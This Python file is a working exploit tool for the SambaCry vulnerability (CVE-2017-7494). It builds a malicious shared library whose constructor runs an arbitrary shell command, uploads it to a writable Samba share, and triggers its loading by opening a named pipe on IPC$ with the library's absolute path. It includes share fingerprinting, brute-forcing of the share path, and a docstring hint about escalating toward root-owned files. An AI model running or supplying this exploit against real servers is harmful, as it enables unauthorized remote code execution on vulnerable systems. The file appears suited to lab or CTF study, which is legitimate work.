#!/usr/bin/env python3
"""SambaCry - CVE-2017-7494 (Samba 3.5.0 - 4.6.3 arbitrary module load).

Samba calls ``is_known_pipename()`` when someone opens a named pipe, and
unpatched versions do not filter ``/`` in the pipe name -> the pipe name is
used as a module path -> upload a ``.so`` to a writable share, then open a pipe
with the absolute path of that file = smbd ``dlopen()`` and runs the constructor
inside the .so.

All conditions are required (missing one makes it fail)
  1. must speak SMB1 (SMB2/3 hits encryption / AlwaysEncrypt errors)
  2. the tree used to open the pipe must be ``IPC$`` (a disk share returns 0xc000003a)
  3. the path must be absolute on the server, e.g. ``/tmp/pwn.so``
  4. the file must actually be uploaded to that path through the share

Examples
--------
python tools/sambacry_cve_2017_7494.py --host 1.2.3.4 --list
python tools/sambacry_cve_2017_7494.py --host 1.2.3.4 --build pwn.so --cmd "id > /tmp/id.txt"
python tools/sambacry_cve_2017_7494.py --host 1.2.3.4 --share share --upload pwn.so --trigger /tmp/pwn.so
python tools/sambacry_cve_2017_7494.py --host 1.2.3.4 --share share --upload pwn.so --guess pwn.so

Note: the payload is loaded in an smbd child that drops to the session user
(guest = nobody), not root. If you need to read root-owned files, look for
another path such as process env, cron, or a service running as root.
"""

import argparse
import io
import os
import shutil
import subprocess
import sys

try:
    from impacket.smb import SMB, SessionError
    from impacket.smbconnection import SMBConnection
except ImportError:
    sys.exit("impacket is required: python -m pip install impacket")

try:
    sys.stdout.reconfigure(encoding="utf-8")
except Exception:
    pass

# share paths common in lab/docker environments (used with --guess)
GUESS_DIRS = [
    "/share", "/tmp", "/mnt", "/srv/samba/share", "/srv/share", "/home/share",
    "/var/share", "/opt/share", "/data/share", "/var/lib/samba/share",
    "/home/samba/share", "/samba/share", "/app/share", "/files", "/data",
    "/var/samba/share", "/exports/share", "/home/user/share", "/media/share",
    "/mnt/share", "/public", "/srv/files", "/home", "/var", "/opt", "/srv",
]


class RawPath(str):
    """impacket rewrites '/' -> '\\\\' in nt_create_andx(); the vulnerability needs '/'."""

    def replace(self, old, new, *args, **kwargs):
        return self


def connect(host, user="", password="", domain="", timeout=10):
    conn = SMBConnection(host, host, sess_port=445, timeout=timeout)
    conn.login(user, password, domain)
    return conn


def list_shares(conn):
    return [s["shi1_netname"][:-1] for s in conn.listShares()]


def fingerprint(host, user="", password=""):
    s = SMB(host, host)
    s.set_timeout(10)
    s.login(user, password)
    try:
        return {
            "os": s.get_server_os(),
            "lanman": s.get_server_lanman(),
            "name": s.get_server_name(),
            "dialect": s.getDialect(),
        }
    finally:
        try:
            s.logoff()
        except Exception:
            pass


def upload(host, share, local, remote, user="", password=""):
    data = open(local, "rb").read()
    pos = [0]

    def reader(size):
        chunk = data[pos[0]:pos[0] + size]
        pos[0] += len(chunk)
        return chunk

    conn = connect(host, user, password)
    try:
        conn.putFile(share, "/" + remote.lstrip("/"), reader)
    finally:
        conn.logoff()
    return len(data)


def trigger(host, pipe_path, user="", password="", tree="IPC$"):
    """Open a named pipe on IPC$ using the absolute path of the .so"""
    s = SMB(host, host)
    s.set_timeout(10)
    try:
        s.login(user, password)
        tid = s.tree_connect_andx("\\\\%s\\%s" % (host, tree))
        try:
            s.nt_create_andx(tid, RawPath(pipe_path))
            return "OPENED"
        except SessionError as exc:
            return hex(exc.get_error_code())
    finally:
        try:
            s.logoff()
        except Exception:
            pass


def marker_present(host, share, marker, user="", password=""):
    conn = connect(host, user, password)
    try:
        names = [f.get_longname() for f in conn.listPath(share, "*")]
    finally:
        conn.logoff()
    return marker in names


def guess(host, share, remote, marker, user="", password=""):
    for base in GUESS_DIRS:
        path = base.rstrip("/") + "/" + remote.lstrip("/")
        code = trigger(host, path, user, password)
        hit = marker and marker_present(host, share, marker, user, password)
        print("%-34s %s%s" % (path, code, "  <== HIT" if hit else ""))
        if hit:
            return path
    return None


PAYLOAD_C = r"""
#include <stdio.h>
#include <stdlib.h>

__attribute__((constructor)) static void pwn(void) {
    FILE *f = fopen("/tmp/.pwn.sh", "w");
    if (f) {
        fputs("%s\n", f);
        fclose(f);
        system("/bin/sh /tmp/.pwn.sh > /tmp/.pwn.out 2>&1; chmod 666 /tmp/.pwn.out");
    }
}
"""


def build(out, command):
    """Build a .so for x86_64 linux (use gcc if available, otherwise ziglang)"""
    src = os.path.splitext(out)[0] + ".c"
    with open(src, "w", encoding="utf-8") as fh:
        fh.write(PAYLOAD_C % command.replace('"', '\\"'))

    if shutil.which("gcc"):
        cmd = ["gcc", "-shared", "-fPIC", "-O2", "-o", out, src]
    else:
        cmd = [sys.executable, "-m", "ziglang", "cc",
               "-target", "x86_64-linux-gnu.2.17",
               "-shared", "-fPIC", "-O2", "-o", out, src]
    print("[*] " + " ".join(cmd))
    subprocess.run(cmd, check=True)
    print("[+] payload: %s (%d bytes)" % (out, os.path.getsize(out)))


def main():
    ap = argparse.ArgumentParser(description="CVE-2017-7494 SambaCry helper")
    ap.add_argument("--host", required=True)
    ap.add_argument("--user", default="")
    ap.add_argument("--pass", dest="password", default="")
    ap.add_argument("--share", default="share")
    ap.add_argument("--list", action="store_true", help="fingerprint + list shares")
    ap.add_argument("--build", metavar="OUT.SO", help="build the payload .so")
    ap.add_argument("--cmd", default="id > /tmp/id.txt", help="command inside the payload")
    ap.add_argument("--upload", metavar="LOCAL.SO", help="upload the .so into the share")
    ap.add_argument("--remote", default=None, help="destination file name in the share")
    ap.add_argument("--trigger", metavar="ABS_PATH", help="server-side path of the .so")
    ap.add_argument("--guess", metavar="REMOTE_NAME", help="brute-force the share path")
    ap.add_argument("--marker", default="", help="file the payload creates in the share (confirmation)")
    args = ap.parse_args()

    if args.list:
        info = fingerprint(args.host, args.user, args.password)
        print("[*] %(name)s  os=%(os)s  lanman=%(lanman)s  dialect=%(dialect)s" % info)
        conn = connect(args.host, args.user, args.password)
        try:
            for name in list_shares(conn):
                print("    share:", name)
        finally:
            conn.logoff()

    if args.build:
        build(args.build, args.cmd)

    if args.upload:
        remote = args.remote or os.path.basename(args.upload)
        size = upload(args.host, args.share, args.upload, remote,
                      args.user, args.password)
        print("[+] uploaded %s -> \\\\%s\\%s\\%s (%d bytes)"
              % (args.upload, args.host, args.share, remote, size))

    if args.trigger:
        print("[*] trigger %s -> %s"
              % (args.trigger, trigger(args.host, args.trigger,
                                       args.user, args.password)))

    if args.guess:
        hit = guess(args.host, args.share, args.guess, args.marker,
                    args.user, args.password)
        print("[*] hit: %s" % hit if hit else "[!] no candidate hit")


if __name__ == "__main__":
    main()
